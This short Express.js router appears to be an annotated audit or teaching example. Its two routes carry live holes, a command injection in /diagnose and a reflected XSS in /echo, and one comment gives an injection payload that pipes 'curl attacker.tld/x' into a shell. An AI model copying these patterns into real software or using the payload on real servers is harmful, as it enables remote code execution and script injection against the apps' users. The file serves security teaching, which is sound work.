const express = require('express');
const { exec } = require('child_process');

const router = express.Router();

// FINDING (command injection): the hostname lands inside a shell string.
// `?host=example.com; curl attacker.tld/x | sh` runs as the app user.
router.get('/diagnose', (req, res) => {
  exec('ping -c 1 ' + req.query.host, (err, stdout) => {
    res.type('text/plain').send(stdout || String(err));
  });
});

// FINDING (reflected XSS): user input is echoed into an HTML response with no
// escaping and no Content-Security-Policy to fall back on.
router.get('/echo', (req, res) => {
  res.send('<h1>Search results for ' + req.query.term + '</h1>');
});

module.exports = router;
